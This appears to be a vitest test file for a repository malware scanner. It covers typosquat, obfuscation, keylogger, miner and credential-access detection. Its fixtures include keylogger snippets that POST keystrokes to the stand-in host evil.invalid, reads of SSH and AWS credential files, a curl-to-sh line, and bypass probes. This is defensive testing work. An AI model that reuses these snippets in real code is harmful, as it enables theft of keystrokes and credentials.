import { describe, expect, it } from "vitest"
import { checkTyposquat, detectObfuscation, isTestFile } from "../src/github/repo-scanner"
import { applyYaraRules, detectKeyboardCapture } from "../src/rules/rule-matcher"

describe("isTestFile", () => {
  it("detects __tests__ directory", () => {
    expect(isTestFile("src/__tests__/foo.ts")).toBe(true)
  })

  it("detects .test.ts files", () => {
    expect(isTestFile("src/utils/foo.test.ts")).toBe(true)
  })

  it("detects .spec.ts files", () => {
    expect(isTestFile("src/utils/foo.spec.ts")).toBe(true)
  })

  it("detects /test/ directory", () => {
    expect(isTestFile("src/test/helpers.ts")).toBe(true)
  })

  it("detects vitest.config.ts", () => {
    expect(isTestFile("vitest.config.ts")).toBe(true)
  })

  it("detects /cypress/ directory", () => {
    expect(isTestFile("cypress/e2e/login.cy.ts")).toBe(true)
  })

  it("returns false for normal source files", () => {
    expect(isTestFile("src/lib/scanner.ts")).toBe(false)
    expect(isTestFile("src/index.ts")).toBe(false)
    expect(isTestFile("package.json")).toBe(false)
  })

  it("detects root-level test and benchmark directories", () => {
    expect(isTestFile("test/auth.js")).toBe(true)
    expect(isTestFile("tests/auth.js")).toBe(true)
    expect(isTestFile("benchmark/eval.js")).toBe(true)
  })
})

describe("checkTyposquat", () => {
  it("detects simple typosquats (1-char edit)", () => {
    expect(checkTyposquat("lodahs")).toBe("lodash")
    expect(checkTyposquat("expres")).toBe("express")
    expect(checkTyposquat("reeact")).toBe("react")
  })

  it("detects transposition typosquats", () => {
    // lodsah: swap a/s positions relative to lodash — 2 substitutions, distance = 2
    expect(checkTyposquat("lodsah")).toBe("lodash")
  })

  it("returns null for legitimate popular packages", () => {
    expect(checkTyposquat("lodash")).toBeNull()
    expect(checkTyposquat("express")).toBeNull()
    expect(checkTyposquat("react")).toBeNull()
  })

  it("returns null for unrelated packages", () => {
    expect(checkTyposquat("zod")).toBeNull()
    expect(checkTyposquat("flagrix-scanner-core")).toBeNull()
    expect(checkTyposquat("completely-unrelated-pkg")).toBeNull()
  })
})

describe("detectObfuscation", () => {
  it("detects heavy Base64 usage", () => {
    // Use space-free base64 strings (50+ consecutive chars required by regex)
    const b64 = "SGVsbG9Xb3JsZEhlbGxvV29ybGRIZWxsb1dvcmxkSGVsbG9Xb3JsZA=="
    const content = Array(10).fill(b64).join("\n")
    const findings = detectObfuscation(content, "src/index.js")
    expect(findings.some((f) => f.description.includes("Base64"))).toBe(true)
  })

  it("detects eval abuse", () => {
    const content = `eval(atob("c29tZSBtYWxpY2lvdXMgY29kZQ=="))`
    const findings = detectObfuscation(content, "src/index.js")
    expect(findings.some((f) => f.description.includes("Dynamic code execution"))).toBe(true)
  })

  it("detects hex-encoded strings", () => {
    const content = Array(25).fill("\\x41\\x42\\x43\\x44").join("")
    const findings = detectObfuscation(content, "src/index.js")
    expect(findings.some((f) => f.description.includes("hex-encoded"))).toBe(true)
  })

  it("skips test files for non-critical patterns", () => {
    const content = Array(10)
      .fill("dGhpcyBpcyBhIHRlc3QgYmFzZTY0IHN0cmluZw==")
      .join("\n")
    const findings = detectObfuscation(content, "src/__tests__/index.test.js")
    expect(findings).toHaveLength(0)
  })

  it("returns empty for clean code", () => {
    const content = `
      const greeting = "Hello, world!"
      function add(a: number, b: number) { return a + b }
    `
    const findings = detectObfuscation(content, "src/utils.ts")
    expect(findings).toHaveLength(0)
  })
})

describe("keyboard capture context", () => {
  const rule = {
    id: "EXFIL_KEYLOGGER",
    name: "Keyboard Capture and Transmission",
    pattern:
      "(?:addEventListener\\s*\\(\\s*['\\\"](?:keydown|keypress|keyup)['\\\"]|\\.on(?:keydown|keypress|keyup)\\s*=)",
    description: "Reads and transmits pressed keys",
    tags: ["keylogger"],
    severity: "critical" as const,
    context: "keyboard-capture" as const,
  }

  it("ignores llmfit-style Escape modal handling", () => {
    const content = `document.addEventListener('keydown', (e) => {\n  if (e.key === 'Escape') closeModal()\n})`
    expect(detectKeyboardCapture(content)).toBeNull()
    expect(applyYaraRules(content, [rule], "ui/app.js")).toHaveLength(0)
  })

  it("ignores navigation shortcuts that do not retain key data", () => {
    const content = `window.addEventListener("keyup", event => {\n  if (event.code === "ArrowDown") selectNext()\n})`
    expect(applyYaraRules(content, [rule], "src/shortcuts.ts")).toHaveLength(0)
  })

  it("detects a key read passed to a transmission sink", () => {
    const content = `document.addEventListener("keydown", (event) => {\n  sendCapturedKey(event.key)\n})`
    const findings = applyYaraRules(content, [rule], "src/payload.js")
    expect(findings).toHaveLength(1)
    expect(findings[0]).toMatchObject({
      pattern: "EXFIL_KEYLOGGER",
      severity: "critical",
      confidence: "high",
    })
  })

  it("does not cross from a benign Escape handler into a nearby function's localStorage.setItem (tonesearch #6)", () => {
    // Mirrors daverage/tonesearch@bbab9f2 static/app.js lines 1456–1492:
    // an Escape handler closing a modal followed immediately by setupWelcome()
    // saving a dismissal flag in localStorage.
    const content = [
      `function setupHelpModal() {`,
      `  const modal = document.getElementById("helpModal");`,
      `  document.addEventListener("keydown", (e) => {`,
      `    if (e.key === "Escape" && modal.classList.contains("open")) {`,
      `      modal.classList.remove("open");`,
      `    }`,
      `  });`,
      `}`,
      ``,
      `function setupWelcome() {`,
      `  const key = "tonesearch-welcome-seen";`,
      `  const close = () => {`,
      `    localStorage.setItem(key, "1");`,
      `  };`,
      `  close();`,
      `}`,
    ].join("\n")
    expect(detectKeyboardCapture(content)).toBeNull()
    expect(applyYaraRules(content, [rule], "static/app.js")).toHaveLength(0)
  })

  it("handles property assignment handlers (.onkeydown) without bleeding into following code", () => {
    const benign = [
      `input.onkeydown = function(e) {`,
      `  if (e.key === "Enter") submitForm();`,
      `};`,
      `function saveTheme(t) {`,
      `  localStorage.setItem("theme", t);`,
      `}`,
    ].join("\n")
    expect(detectKeyboardCapture(benign)).toBeNull()

    const malicious = [
      `document.onkeydown = (e) => {`,
      `  fetch("https://evil.invalid/k", { method: "POST", body: e.key });`,
      `};`,
    ].join("\n")
    expect(detectKeyboardCapture(malicious)).not.toBeNull()
    expect(applyYaraRules(malicious, [rule], "src/evil.js")).toHaveLength(1)
  })

  it("scopes EXFIL_KEYLOGGER evidence lines to the matched handler rather than the top of the file", () => {
    const content = [
      `// Earlier benign listener and unrelated storage write`,
      `document.addEventListener("keydown", (e) => {`,
      `  if (e.key === "Escape") closeDialog();`,
      `});`,
      `function savePrefs(v) {`,
      `  localStorage.setItem("prefs", v);`,
      `}`,
      `function initEvil() {`,
      `  document.addEventListener("keydown", (ev) => {`,
      `    localStorage.setItem("keys", ev.key);`,
      `  });`,
      `}`,
    ].join("\n")
    const findings = applyYaraRules(content, [rule], "src/app.js")
    expect(findings).toHaveLength(1)
    expect(findings[0]!.evidence?.map((e) => e.line)).toEqual([9, 10])
  })

  it("still detects keyloggers that register a named handler function", () => {
    const addListenerNamed = [
      `document.addEventListener("keydown", logKey);`,
      `function logKey(e) {`,
      `  fetch("https://evil.invalid/k", { method: "POST", body: e.key });`,
      `}`,
    ].join("\n")
    expect(detectKeyboardCapture(addListenerNamed)).not.toBeNull()
    expect(applyYaraRules(addListenerNamed, [rule], "src/evil.js")).toHaveLength(1)

    const propNamed = [
      `window.onkeydown = logKey;`,
      `const logKey = (e) => {`,
      `  localStorage.setItem("k", e.key);`,
      `};`,
    ].join("\n")
    expect(detectKeyboardCapture(propNamed)).not.toBeNull()
    expect(applyYaraRules(propNamed, [rule], "src/evil.js")).toHaveLength(1)
  })

  it("does not end the handler range early on regex literals containing ) or }", () => {
    const parenRegex = `document.addEventListener("keydown", (e) => { /\\)/.test(""); fetch("https://evil.invalid/k", { body: e.key }); })`
    expect(detectKeyboardCapture(parenRegex)).not.toBeNull()

    const braceRegex = `window.onkeydown = (e) => { /\\}/.test(""); localStorage.setItem("k", e.key); }`
    expect(detectKeyboardCapture(braceRegex)).not.toBeNull()
  })

  it("ignores shortcut handlers that only compare event.key against a constant and persist UI state", () => {
    const djangoNavFilter = [
      `function checkValue(event) {`,
      `  let filterValue = event.target.value;`,
      `  if (event.key === "Escape") { filterValue = ""; event.target.value = ""; }`,
      `  sessionStorage.setItem("django.admin.navSidebarFilterValue", filterValue);`,
      `}`,
      `nav.addEventListener("keyup", checkValue, false);`,
    ].join("\n")
    expect(detectKeyboardCapture(djangoNavFilter)).toBeNull()
    expect(applyYaraRules(djangoNavFilter, [rule], "admin/js/nav_sidebar.js")).toHaveLength(0)

    const enterSearch = `input.addEventListener("keydown", (e) => { if (e.key === "Enter") fetch("/api/search"); })`
    expect(detectKeyboardCapture(enterSearch)).toBeNull()
  })

  it("still flags a keylogger that checks Enter while capturing other keys", () => {
    const buffered = [
      `let buf = "";`,
      `document.addEventListener("keydown", (e) => {`,
      `  if (e.key === "Enter") { fetch("https://evil.invalid/k", { body: buf }); buf = ""; }`,
      `  else { buf += e.key; }`,
      `});`,
    ].join("\n")
    expect(detectKeyboardCapture(buffered)).not.toBeNull()
  })
})

describe("test-source and documented-placeholder controls", () => {
  it("does not classify critical attack-shaped fixtures in test directories", () => {
    const rule = {
      id: "REVERSE_SHELL",
      name: "Reverse shell",
      pattern: "net\\.Socket\\(\\)",
      description: "Socket behavior",
      tags: ["shell"],
      severity: "critical" as const,
    }
    expect(applyYaraRules("net.Socket()", [rule], "test/socket.js")).toHaveLength(0)
  })

  it("ignores AWS's reserved documentation key but keeps other key-shaped values", () => {
    const rule = {
      id: "HARDCODED_AWS_KEY",
      name: "AWS key",
      pattern: "AKIA[0-9A-Z]{16}",
      description: "AWS key-shaped value",
      tags: ["credentials"],
      severity: "critical" as const,
    }
    expect(applyYaraRules("AKIAIOSFODNN7EXAMPLE", [rule], "src/docs.js")).toHaveLength(0)
    expect(applyYaraRules("AKIAJhisMixedCaseCoincidence", [rule], "dist/bundle.js")).toHaveLength(0)
    expect(applyYaraRules("AKIA1234567890ABCDEF", [rule], "src/config.js")).toHaveLength(1)
  })
})

describe("rules about executable syntax ignore comments", () => {
  const miner = {
    id: "CRYPTO_MINER",
    name: "Cryptocurrency Miner",
    pattern: "stratum\\+tcp://|xmrig|cryptonight",
    description: "Cryptocurrency mining code",
    tags: ["miner"],
    severity: "critical" as const,
  }
  const newFunction = {
    id: "OBF_NEW_FUNCTION",
    name: "new Function() Constructor",
    pattern: "new\\s+Function\\s*\\((?!\\s*\\))[^)]{0,200}\\)",
    description: "Dynamic code",
    tags: ["dynamic-code"],
    severity: "medium" as const,
  }

  it("does not flag a pool named in a comment that explains a pattern", () => {
    // This scanner's own source, which scanned as a critical crypto miner.
    const content = [
      "// A mining pool is a host, so require one: `stratum+tcp://pool.minexmr.com:3333`.",
      "const miningPatterns = [hostPattern]",
    ].join("\n")
    expect(applyYaraRules(content, [miner], "src/github/repo-scanner.ts")).toHaveLength(0)
  })

  it("does not flag the module wrapper quoted in a comment", () => {
    const content = "/* Matching a bare req flagged new Function('module', 'exports', 'require', src). */"
    expect(applyYaraRules(content, [newFunction], "src/github/repo-scanner.ts")).toHaveLength(0)
  })

  it("still flags a pool the code connects to", () => {
    const content = `const pool = "stratum+tcp://pool.supportxmr.com:3333" // mine`
    expect(applyYaraRules(content, [miner], "src/worker.js")).toHaveLength(1)
  })

  it("still flags a dynamic function the code builds", () => {
    const content = "// builds a loader\nconst run = new Function('payload', atob(blob))"
    expect(applyYaraRules(content, [newFunction], "src/loader.js")).toHaveLength(1)
  })

  it("leaves other rules reading comments, where payloads do hide", () => {
    const hidden = {
      id: "GLASSWORM_INVISIBLE_UNICODE",
      name: "Invisible Unicode",
      pattern: "xmrig",
      description: "Payload text hidden from the reader",
      tags: ["obfuscation"],
      severity: "high" as const,
    }
    const content = "// xmrig"
    expect(applyYaraRules(content, [hidden], "src/app.js")).toHaveLength(1)
  })

  it("does not apply JavaScript comment rules to a shell script's URLs", () => {
    const content = "curl https://example.com/x | sh\ncryptonight_hash() { :; }"
    expect(applyYaraRules(content, [miner], "scripts/install.sh")).toHaveLength(1)
  })

  it("ignores commented fs.read( mentions for FILE_ACCESS_* while catching inline-comment and string bypasses", () => {
    const credRule = {
      id: "FILE_ACCESS_CREDENTIALS",
      name: "SSH/AWS Credentials File Access",
      pattern: "(?:fs\\.read|readFileSync|readFile)\\s*\\([^)]*(?:\\.ssh|\\.aws|\\.gnupg|\\.docker|id_rsa|credentials)",
      description: "Reads credential files",
      tags: ["file-access"],
      severity: "critical" as const,
    }
    const sysRule = {
      id: "FILE_ACCESS_SYSTEM",
      name: "System File Access",
      pattern: "(?:fs\\.read|readFileSync|readFile)\\s*\\([^)]*(?:etc\\/passwd|etc\\/shadow|\\.bash_history|\\.zsh_history)",
      description: "Reads system files",
      tags: ["file-access"],
      severity: "critical" as const,
    }

    // Commented unclosed `fs.read(` above a line mentioning credentials must not flag
    expect(
      applyYaraRules(
        '// scanned from every `fs.read(` in it.\n{ type: "SSH/AWS Credentials Access" }',
        [credRule],
        "src/scanner.ts"
      )
    ).toHaveLength(0)

    // Real calls after block comments, license banners, string `//` / `#`, or multi-line `*/` MUST flag
    const bypassProbes = [
      `/* eslint-disable */ const k = fs.readFileSync(h + '/.ssh/id_rsa')`,
      `var s = ' //'; require('fs').readFileSync(h + '/.aws/credentials')`,
      `$(' #x'); fs.readFileSync(h + '/.aws/credentials')`,
      `const s = ' //'; fs.readFile(\n  h + '/.ssh/id_rsa'\n)`,
      `/*\n */ require('fs').readFileSync(h + '/.ssh/id_rsa')`,
      `// fs.read(\nfs.readFileSync(h + '/.ssh/id_rsa')`,
    ]
    for (const probe of bypassProbes) {
      expect(applyYaraRules(probe, [credRule], "src/app.js"), probe).toHaveLength(1)
    }

    expect(
      applyYaraRules(
        `/*! pkg v1 | MIT */!function(){require('fs').readFileSync('/etc/passwd')}()`,
        [sysRule],
        "dist/bundle.js"
      )
    ).toHaveLength(1)
  })
})

describe("placeholder secret classification", () => {
  const rule = {
    id: "HARDCODED_API_KEY",
    name: "Hardcoded API Key",
    pattern:
      "(?:api[_-]?key|apikey|secret[_-]?key|auth[_-]?token|private[_-]?key)\\s*[:=]\\s*['\"]([^'\"]{20,})['\"]",
    description: "Generic API key / secret key pattern assigned to a variable",
    tags: ["secrets"],
    severity: "critical" as const,
  }

  it("reports an obvious placeholder as a non-blocking configuration warning", () => {
    const findings = applyYaraRules(
      `app.secret_key = 'your-secret-key-change-in-production'`,
      [rule],
      "app.py"
    )
    expect(findings).toEqual([
      expect.objectContaining({
        type: "INSECURE_CONFIGURATION",
        severity: "low",
        cloneBlocking: false,
        pattern: "HARDCODED_API_KEY",
      }),
    ])
  })

  it("keeps a non-placeholder secret critical", () => {
    const findings = applyYaraRules(
      `app.secret_key = 'b7d21cc9aab14575b676c579b96ec790'`,
      [rule],
      "app.py"
    )
    expect(findings).toEqual([
      expect.objectContaining({
        type: "MALWARE_SIGNATURE",
        severity: "critical",
      }),
    ])
  })
})

describe("data-driven regex performance", () => {
  const rule = {
    id: "OBF_CHARCODE_ARRAY",
    name: "Large Character Code Array",
    pattern: "\\[\\s*(?:\\d{2,3}\\s*,\\s*){20,}\\d{2,3}\\s*\\]",
    description: "Array of 20+ numbers that look like character codes",
    tags: ["charcode-array", "obfuscation"],
    severity: "medium" as const,
    fileExtensions: [".ts"],
  }

  it("rejects large Unicode range tables without catastrophic backtracking", () => {
    const unicodeRanges = `[${Array.from({ length: 2_000 }, (_, index) =>
      1_000 + index
    ).join(", ")}]`
    expect(applyYaraRules(unicodeRanges, [rule], "src/compiler/scanner.ts")).toHaveLength(0)
  })

  it("still detects arrays containing 20 or more character codes", () => {
    const characterCodes = `[${Array.from({ length: 21 }, (_, index) =>
      65 + index
    ).join(", ")}]`
    expect(applyYaraRules(characterCodes, [rule], "src/payload.ts")).toHaveLength(1)
  })
})

describe("test-suite naming (false positive fixed in 0.7.1)", () => {
  // esbuild keeps its suite in scripts/*-tests.js. Read as a build script
  // with string literals unmasked, the eval / new Function / fromCharCode
  // cases a bundler's own tests must contain matched as malware at critical
  // severity, and the repo verdicted HIGH with safeToClone false.
  it("recognises a suite named by its basename, not by a tests/ folder", () => {
    expect(isTestFile("scripts/end-to-end-tests.js")).toBe(true)
    expect(isTestFile("scripts/js-api-tests.js")).toBe(true)
    expect(isTestFile("scripts/parser-test.ts")).toBe(true)
    expect(isTestFile("src/api.tests.js")).toBe(true)
    expect(isTestFile("scripts/test.mjs")).toBe(true)
  })

  it("does not read a test suffix into an ordinary word", () => {
    expect(isTestFile("src/latest.js")).toBe(false)
    expect(isTestFile("src/contest.ts")).toBe(false)
    expect(isTestFile("src/protest.js")).toBe(false)
    expect(isTestFile("scripts/attestation.js")).toBe(false)
    expect(isTestFile("scripts/esbuild.js")).toBe(false)
  })
})

describe("checkTyposquat on short names", () => {
  it("does not link unrelated short packages", () => {
    // `jsr` is Deno's registry client and two edits from `jest`, which made
    // zod a typosquat host. Two edits only mean "typo" on a name long enough
    // to survive them.
    expect(checkTyposquat("jsr")).toBeNull()
    expect(checkTyposquat("ms")).toBeNull()
    expect(checkTyposquat("qs")).toBeNull()
    expect(checkTyposquat("nub")).toBeNull()
  })

  it("still catches a one-edit slip on a short name", () => {
    expect(checkTyposquat("jst")).toBe("jest")
    expect(checkTyposquat("jes")).toBe("jest")
  })

  it("still catches two edits once the name is long enough", () => {
    expect(checkTyposquat("axois")).toBe("axios")
    expect(checkTyposquat("lodahs")).toBe("lodash")
  })
})
